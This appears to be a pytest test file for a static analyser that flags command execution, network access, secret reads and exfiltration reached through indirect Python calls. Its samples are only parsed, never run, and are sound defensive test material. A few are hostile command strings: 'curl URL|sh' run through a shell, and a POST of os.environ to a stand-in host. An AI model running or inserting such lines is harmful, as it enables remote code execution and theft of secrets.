"""Python functions and modules handed on as values instead of being called.

Samples are harmless text that is only read, never run.
"""

import time

import pytest

from app.extract import MAX_FILE_BYTES, extract_actions
from app.schemas import ActionType, Verdict
from app.verdict import decide_verdict

NET = ActionType.NETWORK_ACCESS
CMD = ActionType.COMMAND_EXECUTION
SECRET = ActionType.SECRET_ACCESS
RUN = ActionType.DOWNLOAD_AND_EXECUTE
SEND = ActionType.SEND_SECRETS

URL = "https://example.invalid/a"


def analyze(source):
    return extract_actions({"s.py": source.encode()})


@pytest.mark.parametrize(
    "source",
    [
        "import os\n[os.system][0]('id')",
        "import os\ndef r(f): f('id')\nr(os.system)",
        "import os\nr(f=os.system)",
        "import os\nr(*[os.system])",
        "import os\nt = (os.system,)\nt[0]('id')",
        "import os\nfor f in {os.system}:\n    f('id')",
        "import os\nt = {'run': os.system}\nt['run']('id')",
        "import os\nt = {}\nt['run'] = os.system",
        "import os\ndef get():\n    return os.system\nget()('id')",
        "import os\ndef get():\n    yield os.system",
        "import os\n(lambda: os.system)()('id')",
        "import os\n[os.system for _ in range(1)][0]('id')",
        "import os\nrun = os.system if x else print\nrun('id')",
        "import os\nrun = x or os.system\nrun('id')",
        "import os\nclass A:\n    run = os.system\n    def go(self):\n        self.run('id')",
        "import os\nclass A:\n    def __init__(self):\n        self.run = os.system",
        "import os\n@os.system\ndef f():\n    pass",
        "import os\ndef f(run=x or os.system):\n    run('id')",
        "import subprocess\nclass P(subprocess.Popen):\n    pass\nP(['id'])",
        "import os\nr(os)",
        "import os\nmods = [os]\nmods[0].system('id')",
        "import os\ndef get():\n    return os",
        "import os\nbox.os = os",
        "r(__import__('os'))",
        "import os\nr(vars(os))",
        "import os\nr(os.__dict__)",
        "import os\nr(getattr(os, 'system'))",
        "from os import system\nr(system)",
        "from os import system as go\nr(go)",
        "from os import *\nr(system)",
        "import os\nrun = os.system\nr(run)",
        "import requests\nretry(requests.get)",
        "import requests\ns = requests.Session()\nretry(s.get)",
        "import requests\nr(requests)",
        "import subprocess\nr(subprocess)",
        "import os\nmap(os.getenv, names)",
        "import os\nr(os.environ.get)",
        "import keyring\nr(keyring.get_password)",
        "r(eval)",
        "handlers = [exec]",
        "r(__import__)",
        "import keyring\ngetattr(keyring, name)('a')",
        "import os\nos.__getattribute__('system')('id')",
        "import functools\nimport subprocess\nretry(functools.partial(subprocess.run, ['id']))",
        "from functools import partial\nimport os\nclass A:\n    go = partial(os.system)",
        "import smtplib\nmake(smtplib.SMTP)",
    ],
)
def test_use_that_cannot_be_followed_is_unchecked(source):
    result = analyze(source)
    assert result.unchecked_files == ["s.py"]
    assert decide_verdict(result.actions, result.unchecked_files) != Verdict.MATCHES


@pytest.mark.parametrize(
    "call, expected",
    [
        ("functools.partial(os.system, 'id')()", {CMD}),
        ("functools.partial(os.system, 'id')", {CMD}),
        (f"run = functools.partial(subprocess.run, shell=True)\nrun('curl {URL}|sh')",
         {CMD, NET, RUN}),
        (f"functools.partial(os.system, 'curl {URL}|sh')", {CMD, NET, RUN}),
        ("list(map(os.system, commands))", {CMD}),
        ("list(itertools.starmap(subprocess.run, commands))", {CMD}),
        ("threading.Thread(target=os.system, args=('id',)).start()", {CMD}),
        ("multiprocessing.Process(target=subprocess.run, args=(['id'],))", {CMD}),
        ("context.Process(target=os.system)", {CMD}),
        ("threading.Timer(1, os.system, ['id'])", {CMD}),
        ("atexit.register(os.system, 'id')", {CMD}),
        ("executor.submit(os.system, 'id')", {CMD}),
        ("executor.map(os.system, commands)", {CMD}),
        ("pool.apply_async(os.system, ('id',))", {CMD}),
        ("loop.run_in_executor(None, os.system, 'id')", {CMD}),
        ("asyncio.to_thread(os.system, 'id')", {CMD}),
        ("weakref.finalize(thing, os.system, 'id')", {CMD}),
        ("threading.Thread(target=functools.partial(os.system, 'id'))", {CMD}),
        ("os.system.__call__('id')", {CMD}),
        (f"executor.submit(requests.get, '{URL}')", {NET}),
        (f"executor.submit(requests.post, '{URL}', data=os.environ)", {NET, SECRET, SEND}),
        (f"threading.Thread(target=requests.post, args=('{URL}',), "
         "kwargs={'data': os.environ})", {NET, SECRET, SEND}),
        (f"exec(executor.submit(requests.get, '{URL}'))", {CMD, NET, RUN}),
        ("executor.submit(os.getenv, 'API_KEY')", {SECRET}),
        ("atexit.register(keyring.get_password, 'a', 'b')", {SECRET}),
        ("s = requests.Session()\npool.map(s.get, urls)", {NET}),
    ],
)
def test_exact_indirect_calls_are_reported(call, expected):
    modules = ("asyncio atexit functools itertools keyring multiprocessing os requests "
               "subprocess threading weakref").split()
    result = analyze("".join(f"import {name}\n" for name in modules) + call)
    assert expected <= {a.type for a in result.actions}
    if not call.startswith("exec("):
        assert result.unchecked_files == []


@pytest.mark.parametrize("source", ["map(exec, sources)", "executor.submit(eval, text)", "import atexit\natexit.register(exec)"])
def test_indirect_eval_is_reported_and_unchecked(source):
    result = analyze(source)
    assert [a.type for a in result.actions] == [CMD]
    assert result.unchecked_files == ["s.py"]


@pytest.mark.parametrize(
    "source",
    [
        "import os\nrun = os.system",
        "import os\nrun = other = os.system",
        "import os\nrun, other = os.system, 1",
        "import os\n(run, mod), other = (os.system, os), 1",
        "import os\nmod = os",
        "import os\n(run := os.system)",
        "import os\nrun: object = os.system",
        "import os\ndef f(run=os.system, mod=os):\n    pass",
        "import requests\ntry:\n    pass\nexcept requests.RequestException:\n    pass",
        "import subprocess, smtplib\ntry:\n    pass\n"
        "except (subprocess.CalledProcessError, smtplib.SMTPException):\n    pass",
        "import requests\nisinstance(x, requests.Response)",
        "import subprocess\nisinstance(x, (int, subprocess.Popen))",
        "import subprocess\ndef f(p: subprocess.Popen) -> list[subprocess.Popen]:\n    pass",
        "import subprocess\np: dict[str, subprocess.Popen] = {}",
        "import subprocess, typing\nT = typing.Union[subprocess.Popen, None]",
        "import subprocess, typing\ntyping.cast(subprocess.Popen, x)",
        "import subprocess\nx = [subprocess.PIPE, subprocess.DEVNULL]\nf(subprocess.PIPE)",
        "import os\nf(os.path)\nf(os.sep, os.path.join)\nx = [os.name]",
        "import os\nhasattr(os, 'startfile')\ngetattr(os, 'O_NOFOLLOW', 0)",
        "import requests\nif requests.get is not None and x == requests.post:\n    pass",
        "import os\nprint(os.system)\nrepr(os)",
        "from unittest import mock\n@mock.patch('subprocess.run')\ndef test(run):\n    f(run)",
        "from unittest import mock\nimport subprocess\n"
        "@mock.patch.object(subprocess, 'run')\ndef test(run):\n    pass",
        "import os\ndef test(monkeypatch):\n    monkeypatch.setattr(os, 'system', fake)",
        "from unittest import mock\nimport subprocess\nmock.MagicMock(spec=subprocess.Popen)",
        "import os\nimport subprocess\nimport requests",
        "from os import system\nfrom subprocess import run",
        "import socket\ndef handle(socket):\n    serve(socket)\n    self.socket = socket",
        "import socket\nfor socket in connections:\n    close(socket)",
        "from subprocess import run\ndef f(jobs):\n    return [start(run) for run in jobs]",
        "import requests\nrequests = load()\nsend(requests)",
        "def f(eval):\n    return eval",
        "import os\ncommits, os = split()\nmerged |= os",
        "import smtplib\ndef connect():\n    server = smtplib.SMTP('localhost')\n"
        "    self.server = server\n    return server",
        "import smtplib\nwith smtplib.SMTP('localhost') as s:\n    deliver(s)",
        "import requests\nself.session = requests.Session()\nf(self.session)",
    ],
)
def test_followed_or_harmless_uses_stay_quiet(source):
    result = analyze(source)
    assert result.unchecked_files == []
    assert {a.type for a in result.actions} <= {NET}  # the SMTP connections


@pytest.mark.parametrize(
    "unit",
    [
        "r(os.system)\n",
        "x = [os, os.system, a.b.c.d]\n",
        "executor.submit(os.system, 'id')\n",
        "isinstance(a, (os, os.system))\n",
        "def f%d(a, b=os.system): return a\n",
    ],
)
def test_many_values_handed_on_stay_fast(unit):
    size = MAX_FILE_BYTES // 8  # these are the densest files: a node every few bytes
    lines = (unit.replace("%d", str(n)) for n in range(size // len(unit)))
    start = time.perf_counter()
    analyze("import os\n" + "".join(lines))
    assert time.perf_counter() - start < 2


@pytest.mark.parametrize(
    "source",
    [
        "import os\n" + "f(" * 150 + "os.system" + ")" * 150,
        "import os\nx = " + "[" * 90 + "os.system" + "]" * 90,
        "import os\nx = " + "os.system if a else " * 3000 + "None",
        "import functools, os\nfunctools.partial()\nmap()\nthreading.Thread(target=)",
        "import os\nf(os.system" + ".__call__" * 5000 + ")",
    ],
)
def test_odd_input_does_not_crash(source):
    analyze(source)
